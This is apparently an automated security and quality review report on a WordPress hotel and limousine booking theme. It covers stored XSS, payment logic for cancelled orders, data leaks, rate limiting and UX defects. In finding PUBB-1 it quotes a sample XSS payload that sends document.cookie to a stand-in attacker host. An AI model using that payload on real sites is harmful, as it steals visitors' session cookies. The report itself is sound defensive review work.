# Review Report: REV-PUBB (Server-Rendered Public Pages & Order/Payment Controllers)

### PUBB-1. Unescaped ACF fields and post data in `templates/page-route-limo.php` allow Stored XSS
- Severity: high
- Category: security
- Location: vielimousine-child/templates/page-route-limo.php:73-93, 114-118, 138-150, 166, 180-195, 212-266, 286, 320-330
- Problem: Throughout `page-route-limo.php`, ACF fields and post values are echoed directly into HTML elements and attributes (`href`, `src`) without escaping (`esc_html()`, `esc_url()`, `esc_attr()`, or `wp_kses_post()`). Specifically, `$val['link_reviews']`, `$val['name']`, `$val['job']`, `$val['cmt']`, `$val['link']`, `$val['banner']`, `$title_faq`, `$val['question']`, `$val['answer']`, `$banner_route`, `$title_exp`, `$val['img']`, `$val['title']`, `$val['content']`, `$val['btn_link']`, `$title_tips`, `$gallery`, `$title_posts`, `get_permalink($post->ID)`, and `$post_title` are output raw. Any user or compromised account capable of editing post or option ACF fields can inject arbitrary HTML/JavaScript into public route pages.
- Failure scenario: An editor or compromised author account enters `"><script>fetch('https://attacker.tld/?c='+document.cookie)</script>` into a review name, FAQ question, banner link, or post title; every visitor loading the route limousine page executes the injected script.
- Suggested fix: Wrap plain-text fields in `esc_html()`, rich HTML fields (`cmt`, `answer`, `content`) in `wp_kses_post()`, URLs (`href`, `src`) in `esc_url()`, and attributes in `esc_attr()`. Add `rel="noopener noreferrer"` to `target="_blank"` links.

### PUBB-2. Order lookup and re-checkout endpoints generate active VietQR payment instructions for cancelled, no-show, draft, and refunded orders
- Severity: high
- Category: logic
- Location: vielimousine-child/inc/src/Http/Controllers/OrderLookupController.php:88-97, vielimousine-child/inc/src/Http/Controllers/PublicOrderController.php:119-133
- Problem: `OrderLookupController::lookup()` builds and returns `bank_transfer` instructions (VietQR URL, bank account, amount due, and transfer memo) whenever `$remaining = max(0, total - paid_amount) > 0`, without checking `$order['status']` or `$order['payment_status']`. Similarly, `PublicOrderController::checkout()` (`POST /public/orders/checkout`) only rejects `payment_status === 'paid'` or `status === 'cancelled'`, allowing payment instructions to be generated for orders with `status` in `['no_show', 'draft', 'completed']` or `payment_status === 'refunded'`. Furthermore, `OrderLookupController::lookup()` does not filter out `status === 'draft'` orders at all.
- Failure scenario: An unpaid order expires to `no_show` (releasing its room inventory) or is in `draft`/`refunded` state. A call to `GET /orders/lookup` or `POST /public/orders/checkout` still returns live VietQR bank transfer instructions for the balance, allowing the customer to transfer money for a reservation whose inventory is no longer held.
- Suggested fix: Only build and return `bank_transfer` in `OrderLookupController::lookup()` and allow `PublicOrderController::checkout()` when `in_array($order['status'], ['pending', 'confirmed'], true)` and `in_array($order['payment_status'], ['pending', 'partial'], true)`. Return 404 for `status === 'draft'` in `OrderLookupController::lookup()`.

### PUBB-3. `PublicOrderController::publicView()` leaks `pricing_snapshot` (including internal `cost_total`) in `POST /public/orders` responses
- Severity: high
- Category: security
- Location: vielimousine-child/inc/src/Http/Controllers/PublicOrderController.php:68, 157-180
- Problem: When a customer creates an order via `POST /public/orders`, `PublicOrderController::publicView()` unsets top-level `cost_total`, `profit_total`, and `internal_note` from `$detail`, as well as top-level `cost_total` and `profit_total` from each item in `$detail['items']`. However, each order item returned by `OrderService::buildDetail()` also contains `pricing_snapshot` (populated from `PriceBreakdown::toArray()`, which includes `cost_total`), as well as internal fields like `partner_name` and `supplier_booking_code`. Because `publicView()` does not strip `pricing_snapshot` from `$detail['items']`, internal cost pricing is still exposed in the JSON response of every public order creation.
- Failure scenario: A customer or competitor places an order via `POST /wp-json/vie/v1/public/orders` and inspects `data.items[0].pricing_snapshot.cost_total` in the HTTP 201 response, revealing the hotel's confidential net cost price.
- Suggested fix: Unset `$item['pricing_snapshot']`, `$item['partner_name']`, and `$item['supplier_booking_code']` inside `PublicOrderController::publicView()` (or map items through an explicit public field allowlist).

### PUBB-4. Inline 800ms fallback timer in `success.php` races with deferred Vue module loading, rendering a stuck legacy box alongside the Vue app
- Severity: medium
- Category: logic
- Location: vielimousine-child/inc/templates/frontend/success.php:15-31, vielimousine-child/inc/assets/js/vie-public.js:935-941
- Problem: `success.php` executes an inline `<script>` inside `<body>` that starts an 800ms `setTimeout` before footer scripts finish downloading. When the deferred Vue module bundle (`src/entries/success.ts` and its chunk imports) takes more than 800ms to download over a mobile network, the 800ms timer fires first and unhides `<div class="vie-public" data-vie-success>` (`legacy.style.display = ''`). Once the Vue module finishes downloading (e.g. at 1000ms), it mounts into `[data-vie-public-success]` right before the browser fires `DOMContentLoaded`. Then `vie-public.js` runs its `DOMContentLoaded` listener, sees `vueNotMounted === false`, and skips `initSuccess` without hiding `[data-vie-success]`.
- Failure scenario: A customer opens `/dat-phong-thanh-cong/?code=...&phone=...` on a 3G/4G connection where the Vue bundle takes 1 second to load. At 800ms the legacy fallback container is unhidden; at 1000ms Vue mounts; the customer sees both the Vue app and a permanently stuck box below it saying `"Cảm ơn bạn đã đặt phòng — Đang tải thông tin đơn hàng..."` (even if the order is unpaid or cancelled).
- Suggested fix: Remove the inline 800ms `setTimeout` from `success.php`. In `vie-public.js`, after `DOMContentLoaded` / `window.load`, check whether Vue mounted; only if `vueNotMounted` is true, unhide `[data-vie-success]` and invoke `initSuccess`.

### PUBB-5. Legacy thank-you page polling stops on the first transient error or after 2 minutes while still claiming auto-update, and leaves the manual refresh button permanently disabled on error
- Severity: medium
- Category: ux
- Location: vielimousine-child/inc/assets/js/vie-public.js:327-367, 418-424
- Problem: In `initSuccess()`, status polling runs at most 15 times every 8 seconds (2 minutes total) and immediately calls `clearInterval(timer)` if `fetchOnce()` returns `null` on a single transient network drop or 429 rate limit (line 352: `if (!next || pollCount >= maxPolls) { clearInterval(timer); return; }`). After polling stops, the banner on line 419 continues showing `"⏳ Đang chờ thanh toán. Trang này sẽ tự cập nhật."`, misleading customers who take more than 2 minutes to open their banking app and complete OTP verification. Additionally, clicking `"Kiểm tra trạng thái"` (`[data-vie-refresh]`, lines 363-366) sets `t.disabled = true; t.textContent = 'Đang tải…'`, and if `fetchOnce()` fails when `hasLoadedOrder` is true, `wrap.innerHTML` is not re-rendered and the button remains permanently disabled as `"Đang tải…"`.
- Failure scenario: A customer switches to their banking app on mobile (causing one background fetch to fail or taking 2.5 minutes to complete the transfer). Polling stops permanently while the banner still claims `"Trang này sẽ tự cập nhật"`; if they tap `"Kiểm tra trạng thái"` during a momentary network hiccup, the button freezes on `"Đang tải…"` forever.
- Suggested fix: Do not cancel the polling timer when `fetchOnce()` returns `null` due to a transient error; update the banner message once `pollCount >= maxPolls` to prompt manual refresh; and reset the `[data-vie-refresh]` button state (plus show an inline error notice) in a `finally` block if `fetchOnce()` fails.

### PUBB-6. Order lookup response omits `customer_email`, causing thank-you page to render `"Email xác nhận đã được gửi đến số điện thoại của bạn"`, and partial payments show no receipt confirmation
- Severity: medium
- Category: ux
- Location: vielimousine-child/inc/src/Http/Controllers/OrderLookupController.php:99-122, vielimousine-child/inc/assets/js/vie-public.js:399-420, 467
- Problem: `vie-public.js:467` checks `order.customer_email` to render `"Email xác nhận đã được gửi đến ${order.customer_email ? ... : 'số điện thoại của bạn'}. Vui lòng kiểm tra hộp thư (cả Spam)."`. However, `OrderLookupController::lookup()` never includes `customer_email` in its response, so `order.customer_email` is always `undefined` and every customer is shown the broken Vietnamese copy `"Email xác nhận đã được gửi đến số điện thoại của bạn. Vui lòng kiểm tra hộp thư (cả Spam)."`. Furthermore, when a customer pays a deposit or partial amount (`payment_status === 'partial'`, `paid_amount > 0`), `renderSuccessSummary()` groups `partial` with `pending` and displays `"⏳ Đang chờ thanh toán. Trang này sẽ tự cập nhật."` without acknowledging in the main status banner that a partial payment was received.
- Failure scenario: Any customer viewing the legacy thank-you page sees `"Email xác nhận đã được gửi đến số điện thoại của bạn"`. If they transfer a deposit (`payment_status = 'partial'`), the banner still says `"⏳ Đang chờ thanh toán"` rather than confirming receipt of their deposit.
- Suggested fix: Return a masked `customer_email` (or omit the email sentence when no email is on file) and update the fallback copy; add a distinct banner state when `payment_status === 'partial'` (e.g. `"✓ Đã ghi nhận thanh toán {paid_amount}. Số tiền còn lại: {remaining}."`).

### PUBB-7. `OrderLookupController` exposes internal supplier fields (`partner_name`, `supplier_booking_code`, `source`) and lacks failed-attempt rate limiting against brute-force enumeration
- Severity: medium
- Category: security
- Location: vielimousine-child/inc/src/Http/Controllers/OrderLookupController.php:23-25, 81-82, 103
- Problem: `OrderLookupController::lookup()` exposes internal operational fields (`partner_name`, `supplier_booking_code`, and `source`) in the unauthenticated lookup response. In addition, its only rate limit is `RateLimiter::check('order_lookup_15s', 10, 15)` (10 requests per 15 seconds = 2,400 requests/hour = 57,600 requests/day per IP), which was widened to allow 8-second status polling and does not penalize failed lookups (`$order === null || $order['customer_phone'] !== $phone`) separately per IP or per `code`. This allows sustained brute-force guessing of phone numbers or order codes at 40 attempts/minute without triggering any lockout.
- Failure scenario: An attacker enumerates `/wp-json/vie/v1/orders/lookup` at 35 requests/minute to brute-force phone numbers against order codes, retrieving full customer PII (`customer_name`, `customer_phone`, `pickup`, `dropoff`, `customer_vat`) and internal supplier references (`partner_name`, `supplier_booking_code`).
- Suggested fix: Remove `partner_name`, `supplier_booking_code`, and `source` from `OrderLookupController::lookup()`. Add a dedicated failed-attempt rate limiter (e.g. max 5 failed lookups per 15 minutes per IP and per normalized `code`) that increments only when lookup verification fails.

### PUBB-8. `PublicOrderController::create()` rate limiter uses raw `REMOTE_ADDR`, resets TTL on every request, and uses non-atomic transients
- Severity: medium
- Category: security
- Location: vielimousine-child/inc/src/Http/Controllers/PublicOrderController.php:26-35, 143-152
- Problem: `PublicOrderController::create()` uses a custom `rateLimitExceeded()` method that reads raw `$_SERVER['REMOTE_ADDR'] ?? 'unknown'` instead of `ClientIp::clientIp()` and uses `get_transient()` / `set_transient()` instead of `RateLimiter::check()`. Behind a reverse proxy or CDN, `REMOTE_ADDR` is the proxy address, putting all customers into a single shared 5-order/5-minute bucket. In addition, calling `set_transient($key, $count + 1, self::RATE_LIMIT_WINDOW)` on each attempt resets the full 5-minute TTL window on every request and is subject to read-modify-write race conditions under concurrent requests.
- Failure scenario: Behind a reverse proxy or Cloudflare, 5 customers placing orders within 5 minutes hit the shared `REMOTE_ADDR` limit and block all other customers on the site with HTTP 429 `"Quá nhiều yêu cầu. Vui lòng thử lại sau 5 phút."`.
- Suggested fix: Replace `self::rateLimitExceeded($ip)` with `RateLimiter::check('public_order_create', self::RATE_LIMIT_MAX, self::RATE_LIMIT_WINDOW)` and use `ClientIp::clientIp()` for client IP resolution.

### PUBB-9. Applied coupon discount is never reflected in the checkout summary total or re-validated when booking dates/guests change in `vie-public.js`
- Severity: medium
- Category: logic
- Location: vielimousine-child/inc/assets/js/vie-public.js:144-238, 671-728, 771-816
- Problem: In both `initCheckout()` and `initHotelDetail()` in `vie-public.js`, `applyCoupon()` validates a coupon via `POST /coupons/validate`, sets `appliedCoupon = code`, and displays `"Đã áp dụng mã: −..."` in `couponStatus`. However, it never applies `data.discount` to `currentQuote` or re-renders the order summary (`renderSummary()` / `renderWidget()`), and `/quote` does not accept `coupon_code`. Consequently, the discount row is never shown in the summary panel and `"Tổng cộng"` (`[data-summary-total]` / `[data-widget-total]`) continues displaying the full undiscounted total. Moreover, changing dates, room, or guest counts triggers `refreshQuote()` without re-validating or clearing `appliedCoupon`, leaving a stale discount badge on screen.
- Failure scenario: A customer applies a 200.000đ coupon on `[vie_checkout]`; the coupon status shows `"Đã áp dụng mã: −200.000đ"`, but the `"Tổng cộng"` box on the right still shows the full pre-discount amount. If the customer then changes check-out to 1 night (below the coupon minimum subtotal), the stale `"Đã áp dụng mã: −200.000đ"` badge remains until order submission fails.
- Suggested fix: Store the validated coupon discount in state, subtract it when rendering `renderSummary()` / `renderWidget()`, and re-validate or clear `appliedCoupon` whenever `refreshQuote()` / `refreshAllQuotes()` runs.

### PUBB-10. `[vie_hotel_search]` and `[vie_hotel_rooms]` shortcodes provide no visual feedback on search, drop `adults` selection, use UTC `date()`, and fail when `hotel_id` is omitted
- Severity: medium
- Category: ux
- Location: vielimousine-child/inc/templates/frontend/search-form.php:7-38, vielimousine-child/inc/templates/frontend/room-card.php:10-48, vielimousine-child/inc/templates/frontend/checkout.php:7-49, vielimousine-child/inc/assets/js/vie-public.js:475-508
- Problem: Submitting `[vie_hotel_search]` (`initSearch`) only dispatches a `vie:search:apply` event without querying availability/prices or providing any visual confirmation. `initRooms` listens to `vie:search:apply` and silently rewrites the `href` on `[vie_hotel_rooms]` links to add `checkin` and `checkout`, but drops `detail.adults` (while `checkout.php:43` hardcodes `adults` to `value="2"` instead of reading `$_GET['adults']`). Additionally, `search-form.php:8-9` and `checkout.php:8-9` use PHP `date('Y-m-d')` (UTC in WordPress) instead of `wp_date('Y-m-d')` (defaulting to yesterday's date between 00:00 and 06:59 Vietnam time) without setting `min` attributes on the date inputs, `checkout.php:20` exposes a raw numeric DB ID input (`Mã phòng`) with `value="0"` when `?room_id` is absent, and `room-card.php:10` defaults `$hotelId` to `0` instead of resolving the current hotel post.
- Failure scenario: A customer on a page with `[vie_hotel_search]` and `[vie_hotel_rooms]` selects 4 adults and dates and clicks `"Tìm phòng"`: nothing visually changes on screen; clicking `"Đặt phòng này"` navigates to `/dat-phong/` with `"Số người lớn"` reset to `2`.
- Suggested fix: Pass `adults` in `initRooms` link URLs and prefill `$_GET['adults']` in `checkout.php`; use `wp_date('Y-m-d')` and add `min` attributes to date inputs; resolve `$hotelId` from `get_the_ID()` via `HotelRepository::findByPostId()` when `$atts['hotel_id']` is not supplied; and give clear user feedback when search is applied.

### PUBB-11. Unclosed `<div class="container">` and undefined variable `$autoplay` in `templates/page-route-limo.php` break DOM structure and emit PHP 8.2 warnings
- Severity: medium
- Category: ui
- Location: vielimousine-child/templates/page-route-limo.php:65-66, 283-346
- Problem: In `templates/page-route-limo.php`, `<section class="section home-posts section-padding">` opens three nested `<div>` elements (`<div class="container">` on line 284, `<div class="home-posts__content">` on line 288, and `<div class="swiper-container">` on line 290), but only closes two `</div>` tags before `</section>` on line 343. As a result, `<div class="container">` remains unclosed, causing line 346's `</div>` to close `.container` instead of `.route-primary` and mis-nesting the page footer. Within the same section, line 297 evaluates `if ( $autoplay )` when `$autoplay` is never initialized (emitting a PHP 8.2 `Undefined variable $autoplay` warning), and line 65 reads `$banner_promotion = get_field('lists_banner_promotion','option')` which is never used because line 66 queries `$lists_banner_promotion = get_field('lists_banner_promotion')` without falling back to `$banner_promotion`.
- Failure scenario: Rendering a route page that has related posts (`sl_posts`) triggers a PHP 8.2 undefined variable warning and outputs malformed HTML where `</section>` fails to close `<div class="container">`, breaking layout inheritance for the footer.
- Suggested fix: Add the missing `</div>` before `</section>` on line 343, initialize `$autoplay = get_field('autoplay') ?? false;` and `$swiper_data = '';` before line 297, and fall back to `$banner_promotion` when per-page `lists_banner_promotion` is empty.

### PUBB-12. `PublicAssets::asModule()` discards `wp_add_inline_script()` output, and `PublicAssets::enqueue()` loads legacy assets and generates `wp_rest` nonces on every public page
- Severity: medium
- Category: perf
- Location: vielimousine-child/inc/src/Frontend/PublicAssets.php:42-70, 129-150
- Problem: `PublicAssets::enqueue()` unconditionally enqueues `frontend.css` and `vie-public.js` (along with `wp_localize_script` containing `wp_create_nonce('wp_rest')`) on every public page of the WordPress site, even on pages with no booking shortcodes or where the Vue SPA handles the UI. Furthermore, lines 129-137 attach `window.VieRest=...` via `wp_add_inline_script('vie-public-vue-' . $handleSuffix, ..., 'before')`, but `PublicAssets::asModule()` (lines 143-150) replaces the entire `$tag` parameter (which contains WordPress's `$before_handle` inline script block) with `<script type="module" src="..."></script>`. This discards the Vue inline script completely; `window.VieRest` only exists because `vie-public` was enqueued earlier on the page.
- Failure scenario: Every blog post and static page loads `frontend.css` and `vie-public.js` and embeds a user-specific `wp_rest` nonce into cached HTML; if the redundant `vie-public` enqueue is ever removed from Vue pages, `asModule()` strips `window.VieRest` and breaks the Vue app.
- Suggested fix: In `asModule()`, only add `type="module"` to the main `<script>` tag within `$tag` instead of discarding `$before_handle`/`$after_handle`; only enqueue `vie-public.js` and `frontend.css` on pages that actually render booking shortcodes or hotel templates; and omit `'nonce' => wp_create_nonce('wp_rest')` on public cacheable pages.

### PUBB-13. Unescaped API error message interpolation into `innerHTML` in `vie-public.js`, unescaped `hotel_combo` in `single-hotel.php`, and HTML-entity-encoded `data-hotel-name` passed to Vue
- Severity: medium
- Category: security
- Location: vielimousine-child/inc/assets/js/vie-public.js:159, 336, vielimousine-child/single-hotel.php:198, 214, 217-219
- Problem: In `vie-public.js`, lines 159 and 336 concatenate `e.errors?.[0]?.message` directly into `innerHTML` without `escapeHtml()`. In `single-hotel.php:198`, `get_field('hotel_combo')` is echoed without `wp_kses_post()`, and lines 217-219 output `wp_json_encode($roomsData, JSON_UNESCAPED_UNICODE)` inside `<script type="application/json">` without `JSON_HEX_TAG` (unlike `booking-quote-page.php:34`). Additionally, `single-hotel.php:214` populates `data-hotel-name="<?php echo esc_attr(get_the_title($postId)); ?>"` using `get_the_title()`, which runs `wptexturize` and converts `&`, `-`, and quotes into HTML entities (`&#038;`, `&#8211;`) before `esc_attr()` encodes them for the attribute, causing the Vue app to receive literal HTML entity strings in `dataset.hotelName`.
- Failure scenario: A hotel named `"Melia & Resort - Hồ Tràm"` causes `get_the_title()` to return `"Melia &#038; Resort &#8211; Hồ Tràm"`, which is passed into Vue via `data-hotel-name` and rendered with raw `&#038;` / `&#8211;` entity codes in the booking UI.
- Suggested fix: Escape error messages with `escapeHtml()` (or assign via `textContent`) in `vie-public.js:159, 336`; wrap `get_field('hotel_combo')` in `wp_kses_post()`; add `JSON_HEX_TAG | JSON_HEX_AMP` to `wp_json_encode()` in `single-hotel.php:218`; and pass `$hotel['name'] ?? wp_strip_all_tags(get_post_field('post_title', $postId))` to `data-hotel-name` in `single-hotel.php:214`.

### PUBB-14. SEO & heading defects: `single-hotel.php` lacks an `<h1>`, `ShortcodeRegistry::neutralSuccessTitle` does not filter `<title>`, and gallery thumbnails load duplicate `'large'` images
- Severity: medium
- Category: ui
- Location: vielimousine-child/single-hotel.php:112, 166-184, 272, vielimousine-child/inc/src/Frontend/ShortcodeRegistry.php:14, 22-33
- Problem: In `single-hotel.php:112`, the hotel title is rendered as `<p class="heading-title hotel_single-title"><?php the_title(); ?></p>`, leaving the single hotel page without any `<h1>` element while subsections use `<h2>` and the sidebar jumps to `<h4>` (line 272). In lines 175-183 of `single-hotel.php`, `.hotel_gallery-nav` renders a second full set of `'large'` images (`wp_get_attachment_image($tour_image['id'], 'large')`) just for thumbnail navigation dots. Meanwhile, `ShortcodeRegistry::neutralSuccessTitle()` (line 14) only hooks `the_title` and does not filter `single_post_title` or `document_title_parts`, so the browser `<title>` tag on `/dat-phong-thanh-cong/` still displays `"Đặt phòng thành công"` even when an order is unpaid or cancelled.
- Failure scenario: Search engines and screen readers inspecting a hotel page find no `<h1>` heading, while mobile visitors download every gallery image at `'large'` resolution twice; on the order status page, an unpaid or failed order still shows `"Đặt phòng thành công"` in the browser tab title.
- Suggested fix: Change `<p class="heading-title hotel_single-title">` to `<h1 class="heading-title hotel_single-title">` in `single-hotel.php:112`, use `'thumbnail'` image size in `.hotel_gallery-nav`, and filter `single_post_title` / `document_title_parts` in `ShortcodeRegistry`.

### PUBB-15. Accessibility and mobile touch-target defects across public templates and `frontend.css`
- Severity: medium
- Category: a11y
- Location: vielimousine-child/inc/assets/css/frontend.css:135, vielimousine-child/inc/templates/frontend/checkout.php:77-83, vielimousine-child/inc/assets/js/vie-public.js:414-420, vielimousine-child/templates/page-route-limo.php:142-153
- Problem: Several public UI controls fail accessibility and mobile touch-target requirements: (1) `.vh-copy-btn` (`"Sao chép"` buttons for bank account, amount, and transfer memo in `frontend.css:135`) has `padding: 0.2rem 0.55rem; font-size: 0.78rem` with no `min-height` (~24px tall), making it hard to tap on mobile screens; (2) the coupon code input in `checkout.php:77` has no `<label>` or `aria-label`, and `[data-coupon-status]` / `[data-error]` (lines 80, 83) lack `role="alert"` or `aria-live="polite"`; (3) `.vh-success-banner` in `vie-public.js:414-420` lacks `role="status"` / `aria-live="polite"`, so screen readers are not notified when polling updates the banner to `"✓ Thanh toán thành công"`; (4) FAQ items in `page-route-limo.php:144-151` use `<div class="tab-title"><p class="title">` without `<button>`, `tabindex`, or `aria-expanded`.
- Failure scenario: A mobile user on the payment instructions screen struggles to tap the 24px `"Sao chép"` button next to the bank account number; a screen-reader user receives no announcement when coupon validation fails or when payment confirmation arrives via polling.
- Suggested fix: Increase `.vh-copy-btn` touch target size (`min-height: 36px`–`44px`, larger padding), add `aria-label="Mã giảm giá"` to the coupon input, add `role="alert"` / `aria-live="polite"` to `[data-error]`, `[data-coupon-status]`, and `.vh-success-banner`, and use `<button type="button" aria-expanded="...">` for FAQ accordion headers.

### PUBB-16. `BookingQuotePage` queries a non-autoloaded option on every request, mounts the Vue app on 404/invalid quote URLs, and `AdminAppLoader` lacks versioned rewrite flushing
- Severity: low
- Category: perf
- Location: vielimousine-child/inc/src/Frontend/BookingQuotePage.php:37-44, 63-103, vielimousine-child/inc/templates/frontend/booking-quote-page.php:24-36, vielimousine-child/inc/src/Frontend/AdminAppLoader.php:10-25
- Problem: `BookingQuotePage::maybeFlushRewrites()` calls `update_option('vie_booking_quote_rewrite_version', self::REWRITE_VERSION, false)` with `$autoload = false`, causing `get_option('vie_booking_quote_rewrite_version')` to run an extra database query on every `wp_loaded` hook across the site. Furthermore, when `/booking/{id}` resolves to `$status = 404` (malformed ID, non-existent quote, or revoked/draft quote), `booking-quote-page.php:24` only shows the server-rendered unavailable message if `$assets === null`; otherwise it still loads and boots the Vue SPA (`data-public-id=""` or the 404 ID), triggering an unnecessary REST request that also returns 404. Meanwhile, `AdminAppLoader` only flushes rewrites on `after_switch_theme`, so `/vie-admin` returns 404 on already-active themes until permalinks are manually saved.
- Failure scenario: Every WordPress request executes an extra `SELECT` query for `vie_booking_quote_rewrite_version`; a customer opening a revoked `/booking/{id}` link downloads the entire Vue bundle just to fetch a second 404 from the REST API.
- Suggested fix: Pass `$autoload = true` to `update_option('vie_booking_quote_rewrite_version', ...)` (and add versioned rewrite flushing to `AdminAppLoader`); render the server-side unavailable `<main>` block in `booking-quote-page.php` whenever `$status !== 200` or `$assets === null`.

### PUBB-17. `PublicRoomPriceController` fetches up to 10,000 price rows across all hotels before filtering `room_id` in PHP and lacks rate limiting, while `QuoteInquiryController` leaks raw DB exception messages
- Severity: low
- Category: perf
- Location: vielimousine-child/inc/src/Http/Controllers/PublicRoomPriceController.php:13-96, vielimousine-child/inc/src/Http/Controllers/QuoteInquiryController.php:71-77
- Problem: `PublicRoomPriceController::index()` calls `$repo->all(['date_from' => $dateFrom, 'date_to' => $dateTo, 'is_active' => 1, 'per_page' => 2000, 'page' => $page])` without filtering by `room_id IN ($activeIds)` in SQL, loading up to 10,000 rows across all rooms and hotels into PHP memory and discarding non-matching rows in a foreach loop (line 86). The endpoint also has no rate limit. Separately, `QuoteInquiryController::create()` (line 75) returns raw `$e->getMessage()` in its HTTP 500 response when `QuoteInquiryRepository::create()` throws.
- Failure scenario: Every hotel page load requesting 180 days of calendar prices scans thousands of unrelated room-price rows in MySQL and PHP; a database error during quote inquiry submission leaks internal exception details to the client.
- Suggested fix: Pass `room_ids` (`$activeIds`) into the repository SQL query in `PublicRoomPriceController::index()`, add `RateLimiter::check('public_room_prices', 30, 60)`, and return a generic Vietnamese error message on line 75 of `QuoteInquiryController.php`.

## Summary

| Severity | Count |
|---|---|
| high | 3 |
| medium | 12 |
| low | 2 |
| **Total** | **17** |
